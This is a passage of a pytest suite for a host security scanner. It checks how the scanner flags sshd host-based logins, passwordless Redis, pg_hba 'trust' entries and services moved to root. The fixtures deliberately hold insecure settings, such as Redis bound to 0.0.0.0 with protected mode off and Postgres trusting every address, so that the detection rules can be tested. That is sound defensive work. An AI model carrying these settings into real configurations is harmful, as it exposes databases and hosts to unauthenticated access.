    _, found, gaps = _judge(_outputs(sshd={"rc": 0, "stdout": both}))
    assert gaps["sshd"] is None and not [f for f in found if f["layer"] == "hardening"], "only /etc is read then"


@pytest.mark.parametrize("name", ["\u00ff.conf", "\udcff.conf", "x\ud800.conf"])
def test_a_drop_in_name_that_is_not_ascii_is_a_gap_and_never_a_crash(name):
    """sshd sorts and matches bytes; a lone surrogate could not even be encoded (it crashed the run)."""
    listed = _sshd(["Include /etc/ssh/sshd_config.d/*.conf"], (f"/etc/ssh/sshd_config.d/{name}", ["PermitRootLogin yes"]),
                   ("/etc/ssh/sshd_config.d/a.conf", ["PermitRootLogin no"]))  # fmt: skip
    config = triage.read_sshd(listed)
    assert any("not ASCII" in g for g in config.gaps) and triage.sshd("h", listed, config=config) == []


# ── review of 95cb9e8: the bound's parts ────────────────────────────────────────────────────────────
def test_the_budget_is_the_base_plus_a_rate_per_mib_of_the_largest_output():
    """Review of 73eb8d4: the largest output, not the sum: padding every collector buys no more
    than one full one (21 s at the 8 MiB collection cap, not 133 s)."""
    assert layer._budget({"passwd": {"stdout": "root:x:0:0::/root:/bin/sh\n"}, "sudo": None}) == pytest.approx(
        layer.JUDGE_CPU_SECONDS, abs=0.01
    )
    padded = {"cron": {"stdout": "x" * (3 << 20)}, "caps": {"stdout": "y" * (3 << 20)}, "keys": {"stdout": "z"}}
    assert layer._budget(padded) == pytest.approx(layer.JUDGE_CPU_SECONDS + 3 * layer.JUDGE_CPU_PER_MIB)


def test_the_child_s_own_processor_limit_is_twice_its_budget(monkeypatch):
    """The child's limit stands where the parent cannot read the child's processor time."""
    limits, sent = [], []

    class Conn:
        def send(self, message):
            sent.append(message)

        def close(self):
            pass

    monkeypatch.setattr(sys, "stdout", sys.stdout)  # the child points both at /dev/null
    monkeypatch.setattr(sys, "stderr", sys.stderr)
    monkeypatch.setattr(layer, "_limit_child", lambda memory, cpu: limits.append((memory, cpu)))
    monkeypatch.setattr(layer, "_judge", lambda host, outputs, marker, *_: ("row", {}))
    layer._judge_child(Conn(), _host("h1"), {}, MARK, 10.3)
    sys.stdout.close()
    assert limits == [(layer.JUDGE_MEMORY, 21)] and sent == [("ok", ("row", {}))]


@pytest.mark.parametrize(
    ("current", "want", "expected"),
    [
        ((-1, -1), (10, 10), (10, 10)),
        ((3, -1), (10, 10), (3, 10)),
        ((-1, 8), (10, 10), (8, 8)),
        ((20, 30), (10, 10), (10, 10)),
    ],
)
def test_cap_only_lowers_limits_and_keeps_an_operator_s_lower_one(monkeypatch, current, expected, want):
    import resource

    infinity = resource.RLIM_INFINITY
    current = tuple(infinity if value == -1 else value for value in current)
    set_to = []
    monkeypatch.setattr(resource, "getrlimit", lambda kind: current)
    monkeypatch.setattr(resource, "setrlimit", lambda kind, limits: set_to.append(limits))
    layer._cap(resource.RLIMIT_CPU, *want)
    assert set_to == [expected]


def test_processor_time_is_read_only_for_our_own_children():
    import os
    import subprocess
    import time

    spinner = subprocess.Popen([sys.executable, "-c", "while True: pass"])
    try:
        deadline = time.monotonic() + 20  # a loaded machine may give the spinner little time
        while layer._cpu_seconds(spinner.pid) <= 0.1 and time.monotonic() < deadline:
            time.sleep(0.1)
        assert layer._cpu_seconds(spinner.pid) > 0.1
    finally:
        spinner.kill()
        spinner.wait()
    assert layer._cpu_seconds(os.getppid()) == 0.0, "not our child: never read as one"
    assert layer._cpu_seconds(os.getpid()) == 0.0, "ourselves: not our child either"
    assert layer._cpu_seconds(2**22 + 12345) == 0.0, "no such process"


@pytest.mark.parametrize(("exitcode", "words"), [(-9, "SIGKILL: out of memory, or killed"),
                                                  (-24, "SIGXCPU: a processor-time limit"),
                                                  (-11, "(SIGSEGV)"), (3, "exit code 3")])  # fmt: skip
def test_a_stopped_child_is_named_by_what_stopped_it(exitcode, words):
    assert words in layer._stopped(exitcode)


def test_processor_time_is_never_read_through_another_namespace_s_proc(monkeypatch):
    """Review of 73eb8d4: in a pid namespace without its own /proc, /proc/<pid> is another
    process (a host daemon, parent pid 1): never read as our child."""
    import os
    import subprocess
    import time

    spinner = subprocess.Popen([sys.executable, "-c", "while True: pass"])
    try:
        deadline = time.monotonic() + 20
        while layer._cpu_seconds(spinner.pid) <= 0.1 and time.monotonic() < deadline:
            time.sleep(0.1)
        assert layer._cpu_seconds(spinner.pid) > 0.1
        real = os.readlink
        monkeypatch.setattr(os, "readlink", lambda path: "1" if path == "/proc/self" else real(path))
        assert layer._cpu_seconds(spinner.pid) == 0.0
    finally:
        spinner.kill()
        spinner.wait()


def test_sshd_host_based_logins_are_findings():
    listed = [("/etc/ssh/sshd_config", "0", "644", ["HostbasedAuthentication yes", "IgnoreRhosts no",
                                                     "PasswordAuthentication no"])]  # fmt: skip
    found = {f["rule"]["id"]: f["rule"]["severity"] for f in triage.sshd("h", listed)}
    assert found == {"triage.sshd_hostbased_auth": "medium", "triage.sshd_rhosts_honoured": "low"}


def test_sshd_defaults_allow_no_host_based_logins():
    listed = [("/etc/ssh/sshd_config", "0", "644", ["PasswordAuthentication no"])]
    assert triage.sshd("h", listed) == []


# --- services that answer with no password, and services moved off their package's user ---------

_REDIS_UNIT = "{ path=/usr/bin/redis-server ; argv[]=/usr/bin/redis-server /etc/redis/redis.conf --supervised systemd ; ignore_errors=no }"


def _redis(lines: list[str], *, address: str = "127.0.0.1", uid: str = "112", execstart: str = _REDIS_UNIT,
           more: dict | None = None) -> tuple[list, str | None]:  # fmt: skip
    proc = {"uid": uid, "unit": "redis-server.service", "addresses": [a for a in address.split(",") if a],
            "argv": triage.execstart_argv(execstart)}  # fmt: skip
    return triage.redis_no_auth("h", [proc], {"/etc/redis/redis.conf": lines, **(more or {})})


def test_redis_with_a_password_is_no_finding():
    assert _redis(["bind 127.0.0.1 -::1", "requirepass s3cret"]) == ([], None)
    assert _redis(["user default on >s3cret ~* +@all"]) == ([], None)
    assert _redis(["requirepass s3cret", "user default off"]) == ([], None)


def test_redis_with_no_password_is_judged_by_where_it_listens_and_who_it_runs_as():
    (local,), _ = _redis(["bind 127.0.0.1 -::1"])
    assert local["rule"]["severity"] == "medium" and "from any account on the host" in local["title"]
    (root,), _ = _redis(["bind 127.0.0.1"], uid="0")
    assert root["rule"]["severity"] == "high" and "runs as root" in root["title"]
    (open_,), _ = _redis(["bind 0.0.0.0", "protected-mode no"], address="*")
    assert (
        open_["rule"]["severity"] == "high"
        and "from anywhere" in open_["title"]
        and "protected mode is off" in open_["title"]
    )
    (cleared,), _ = _redis(["requirepass s3cret", "user default on nopass"])
    assert cleared["rule"]["id"] == "triage.service_no_auth"


def test_redis_explicit_bind_leaves_protected_mode_no_guard():
    # protected mode only restricts non-loopback clients when no bind is configured; an explicit
    # non-loopback bind is reachable regardless, so a passwordless redis there is network-exposed
    (exposed,), _ = _redis(["bind 0.0.0.0", "protected-mode yes"], address="*")
    assert exposed["rule"]["severity"] == "high" and "from anywhere" in exposed["title"]
    # no bind + protected mode on: protected mode does restrict to loopback, so not network-exposed
    (guarded,), _ = _redis(["protected-mode yes"], address="*")
    assert guarded["rule"]["severity"] == "medium" and "from any account on the host" in guarded["title"]


def test_redis_reads_its_includes_and_its_command_line_last():
    unit = _REDIS_UNIT.replace("--supervised systemd", "--protected-mode no --requirepass ''")
    (found,), gap = _redis(["include /etc/redis/extra.conf"], address="*", execstart=unit,
                           more={"/etc/redis/extra.conf": ["requirepass fromfile", "protected-mode yes"]})  # fmt: skip
    assert gap is None and found["rule"]["severity"] == "high", (
        "the command line clears the password and the protection"
    )
    _, gap = _redis(["include /etc/redis/missing.conf"])
    assert gap and "was not collected" in gap
    _, gap = _redis(["aclfile /etc/redis/users.acl"])
    assert gap and "ACL file" in gap


def test_pg_hba_trust_lines_are_findings():
    listed = [("/etc/postgresql/16/main/pg_hba.conf", "0", "640", [
        "# TYPE DATABASE USER ADDRESS METHOD", "local all postgres peer", "local all all trust",
        "host all all 127.0.0.1/32 scram-sha-256", "host all all 198.51.100.0/24 trust", "host all all ::1/128 trust"])]  # fmt: skip
    found = triage.pg_hba_trust("h", listed)
    assert [(f["rule"]["severity"], "trust" in f["title"]) for f in found] == [
        ("medium", True),
        ("high", True),
        ("medium", True),
    ]
    assert "anyone from 198.51.100.0/24" in found[1]["title"]


def test_a_service_moved_to_root_is_a_finding_unless_its_package_runs_it_as_root():
    units = [{"unit": "redis-server.service", "uid": "0", "vendor_user": "redis",
              "changed_by": "/etc/systemd/system/redis-server.service.d/override.conf"},
             {"unit": "cron.service", "uid": "0", "vendor_user": ""},
             {"unit": "postgresql@16-main.service", "uid": "114", "vendor_user": "postgres"},
             {"unit": "x@.service", "uid": "0", "vendor_user": "%i"}]  # fmt: skip
    (found,) = triage.service_user_changed("h", units)
    assert found["rule"]["id"] == "triage.service_runs_as_root" and found["rule"]["severity"] == "high"
    assert found["package"]["name"] == "/etc/systemd/system/redis-server.service.d/override.conf"
    assert "runs as root, but its package runs it as redis" in found["title"]


def test_a_service_still_running_as_root_with_nothing_on_disk_setting_it_is_named_by_its_unit():
    (found,) = triage.service_user_changed("h", [{"unit": "redis-server.service", "uid": "0", "vendor_user": "redis"}])
    assert found["package"]["name"] == "unit:redis-server.service"
    assert "nothing on disk sets that now: it still runs as it was started" in found["title"]


def test_redis_is_judged_on_every_address_it_listens_on():
    # the config read says loopback only; the process listens on a second address too (what it does decides)
    (found,), _ = _redis(["bind 127.0.0.1", "protected-mode no"], address="127.0.0.1,192.0.2.5")
    assert found["rule"]["severity"] == "high" and "192.0.2.5" in found["title"]


def test_redis_started_outside_systemd_or_by_a_wrapper_is_a_gap_never_a_guessed_finding():
    procs = triage.redis_procs("0\t-\t127.0.0.1\t\n")  # started from a shell: no unit, no ExecStart
    assert procs and procs[0]["argv"] == [] and procs[0]["addresses"] == ["127.0.0.1"]
    found, gap = triage.redis_no_auth("h", procs, {"/etc/redis/redis.conf": ["bind 0.0.0.0", "protected-mode no"]})
    assert found == [] and "outside systemd" in gap, "the package's config is not what it reads"
    wrapper = "{ path=/opt/run-redis.sh ; argv[]=/opt/run-redis.sh ; ignore_errors=no }"
    found, gap = _redis(["protected-mode no"], execstart=wrapper)
    assert found == [] and "wrapper" in gap


def test_pg_hba_reads_the_address_and_netmask_form_and_says_when_it_includes_files():
    listed = [("/etc/postgresql/16/main/pg_hba.conf", "0", "640", [
        "host all all 0.0.0.0 0.0.0.0 trust", "host all all 192.0.2.0 0.0.0.0 md5",
        "include_dir conf.d"])]  # fmt: skip
    found = triage.pg_hba_trust("h", listed)
    assert [(f["rule"]["severity"], "anyone from 0.0.0.0" in f["title"]) for f in found] == [("high", True)]
    assert "includes other files" in triage.pg_hba_gap(listed)
    assert triage.pg_hba_gap([("/x/pg_hba.conf", "0", "640", ["local all all peer"])]) is None


def test_ignorerhosts_shosts_only_still_honours_shosts():
    listed = [("/etc/ssh/sshd_config", "0", "644", ["HostbasedAuthentication yes", "IgnoreRhosts shosts-only",
                                                     "PasswordAuthentication no"])]  # fmt: skip
    assert "triage.sshd_rhosts_honoured" in [f["rule"]["id"] for f in triage.sshd("h", listed)]


def _task_cmd(name: str) -> str:
    import yaml

    play = yaml.safe_load((Path(layer.__file__).parent / "ansible" / "playbooks" / "collect_triage.yml").read_text())
    tasks = [t for p in play for t in p.get("tasks", [])]
    return next(t for t in tasks if t.get("name") == name)["ansible.builtin.shell"]["cmd"]


VENDOR = Path("/usr/lib/systemd/system/apache-htcacheclean.service")  # a packaged unit with User= (www-data)


@pytest.mark.skipif(not VENDOR.is_file(), reason="needs a packaged unit with User= on this machine")
@pytest.mark.parametrize(
    "dropin", ["[Service]\nUser = root\n", "[Service]\nExecStart=\nExecStart=+/usr/bin/htcacheclean\n"]
)
def test_the_collector_names_a_drop_in_that_sets_root_however_it_is_written(tmp_path, dropin):
    import subprocess

    conf = tmp_path / "override.conf"
    conf.write_text(dropin)
    stub = tmp_path / "bin"
    stub.mkdir()
    (stub / "systemctl").write_text(f"""#!/bin/sh
case "$*" in
  list-units*) echo "apache-htcacheclean.service loaded active running x" ;;
  *MainPID*) echo 1 ;;
  *FragmentPath*) echo {VENDOR} ;;
  *DropInPaths*) echo {conf} ;;
esac
""")
    (stub / "systemctl").chmod(0o755)
    ran = subprocess.run(["/bin/sh", "-c", _task_cmd("collect: unit_users")], capture_output=True, text=True, timeout=30,
                         env={"PATH": f"{stub}:/usr/bin:/bin", "LC_ALL": "C"})  # fmt: skip
    assert ran.stdout == f"apache-htcacheclean.service\t0\twww-data\t{conf}\n", ran.stdout + ran.stderr


@pytest.mark.parametrize("line", ["host all all 127.0.0.1 0.0.0.0 trust", "host all all 127.0.0.1/0 trust"])
def test_pg_hba_reach_counts_the_mask(line):
    (found,) = triage.pg_hba_trust("h", [("/etc/postgresql/16/main/pg_hba.conf", "0", "640", [line])])
    assert found["rule"]["severity"] == "high", "every address may connect"


def test_a_pg_hba_include_makes_the_services_family_partial():
    pg = {
        "rc": 0,
        "stdout": _files(("/etc/postgresql/16/main/pg_hba.conf", "local all all peer\ninclude_dir conf.d\n")),
    }
    _, _, gaps = _judge(_outputs(pg_hba=pg))
    assert gaps["services"] and "includes other files" in gaps["services"]


@pytest.mark.skipif(
    not VENDOR.is_file() or not Path("/lib").is_symlink(), reason="needs a merged /usr and a packaged unit"
)
def test_the_collector_reads_a_unit_by_its_real_path_not_its_spelling(tmp_path):
    import subprocess

    stub = tmp_path / "bin"
    stub.mkdir()
    (stub / "systemctl").write_text(f"""#!/bin/sh
case "$*" in
  list-units*) echo "apache-htcacheclean.service loaded active running x" ;;
  *MainPID*) echo 1 ;;
  *FragmentPath*) echo /lib/systemd/system/{VENDOR.name} ;;
esac
""")
    (stub / "systemctl").chmod(0o755)
    ran = subprocess.run(["/bin/sh", "-c", _task_cmd("collect: unit_users")], capture_output=True, text=True, timeout=30,
                         env={"PATH": f"{stub}:/usr/bin:/bin", "LC_ALL": "C"})  # fmt: skip
    assert ran.stdout == "apache-htcacheclean.service\t0\twww-data\t-\n", "the package's own unit changed nothing"


def test_the_collector_skips_a_containers_redis_but_keeps_a_sandboxed_host_service(tmp_path):
    import subprocess

    proc = tmp_path / "proc"
    for pid, cgroup in (
        ("100", "0::/system.slice/redis-server.service"),
        ("200", "0::/system.slice/docker-ab12.scope"),
    ):
        (proc / pid).mkdir(parents=True)
        (proc / pid / "comm").write_text("redis-server\n")
        (proc / pid / "status").write_text("Name:\tredis-server\nUid:\t112\t112\t112\t112\n")
        (proc / pid / "cgroup").write_text(cgroup + "\n")
        (proc / pid / "cmdline").write_bytes(b"redis-server 127.0.0.1:6379\0")
    stub = tmp_path / "bin"
    stub.mkdir()
    (stub / "systemctl").write_text(
        "#!/bin/sh\necho '{ path=/usr/bin/redis-server ; argv[]=/usr/bin/redis-server /etc/redis/redis.conf ; }'\n"
    )
    (stub / "ss").write_text("#!/bin/sh\nexit 0\n")
    for tool in ("systemctl", "ss"):
        (stub / tool).chmod(0o755)
    (proc / "self").mkdir()
    (proc / "self" / "cgroup").write_text("0::/user.slice/user-0.slice/session-3.scope\n")  # the collector's own
    cmd = (_task_cmd("collect: redis_proc").replace("/proc/[0-9]*", f"{proc}/[0-9]*")
           .replace("/proc/self/cgroup", f"{proc}/self/cgroup"))  # fmt: skip

    def run() -> list[str]:
        ran = subprocess.run(["/bin/sh", "-c", cmd], capture_output=True, text=True, timeout=30,
                             env={"PATH": f"{stub}:/usr/bin:/bin", "LC_ALL": "C"})  # fmt: skip
        return ran.stdout.splitlines()

    lines = run()
    assert len(lines) == 1 and lines[0].startswith("112\tredis-server.service\t127.0.0.1\t"), lines
    # the scanned host is itself a container that sees the host's cgroup paths: nothing is skipped
    (proc / "self" / "cgroup").write_text("0::/system.slice/docker-ff00.scope\n")
    assert len(run()) == 2


def test_a_pg_hba_title_shows_the_mask():
    (found,) = triage.pg_hba_trust("h", [("/x/pg_hba.conf", "0", "640", ["host all all 127.0.0.1 0.0.0.0 trust"])])
    assert "anyone from 127.0.0.1 0.0.0.0" in found["title"]
